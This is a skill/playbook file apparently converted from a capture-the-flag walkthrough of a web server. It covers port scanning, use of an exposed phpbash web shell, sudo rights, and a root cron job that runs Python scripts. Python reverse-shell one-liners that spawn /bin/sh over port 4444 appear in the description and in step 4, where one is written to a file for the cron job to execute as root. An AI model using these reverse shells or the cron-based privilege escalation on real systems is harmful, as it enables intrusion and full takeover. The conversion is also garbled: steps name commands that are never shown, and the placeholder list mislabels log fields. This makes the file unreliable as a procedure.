---
id: challenge-walkthrough-14b0b3
name: Walkthrough (0cf416)
description: 1,Recon Page check There seems like a phpbash in the web-content, so let's enumerate them. Then i successfully get the phpbash http://{target_ip}/dev/phpbash.php And the /etc/passwd , I found 2 valid user arrexel and scriptmanager the user scriptmanager would be a user to switch and do anything. So, firstly, we need to get the reverse shell and then switch to this user python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);' 
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [nmap, python, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-2c75cdf0b71f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-2c75cdf0b71f.json` (`TECH-E67F1291BC1804B4`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 80/tcp open http Apache httpd 2.4.18 ((Ubuntu)) |_http-title: Arrexel's Development Site |_http-server-header: Apache/2.4.18 (Ubuntu) Service detection performed. Please report any incorrect results at https://nmap.org/submit/ . Nmap done: 1 IP address (1 host up) scanned in 25.25 seconds

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: Matching Defaults entries for www-data on bashed: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User www-data may run the following commands on bashed: (scriptmanager : scriptmanager) NOPASSWD: ALL

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
/sbin/init noprompt
2024/12/06 04:02:01 CMD: UID=0    PID=1262   | python test.py
2024/12/06 04:02:01 CMD: UID=0    PID=1261   | /bin/sh -c cd /scripts; for f in *.py; do python "$f"; done
2024/12/06 04:02:01 CMD: UID=0    PID=1260   | /usr/sbin/CRON -f
2024/12/06 04:03:01 CMD: UID=0    PID=1265   | python test.py
2024/12/06 04:03:01 CMD: UID=0    PID=1264   | /bin/sh -c cd /scripts; for f in *.py; do python "$f"; done
2024/12/06 04:03:01 CMD: UID=0    PID=1263   | /usr/sbin/CRON -f
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
echo "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{target_ip}\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);" > .exploit.py
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** crontab -l * * * * * cd /scripts; for f in *.py; do python "$f"; done

## Placeholders to review

`CMD`, `UID`, `PID`, `CRON`, `AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
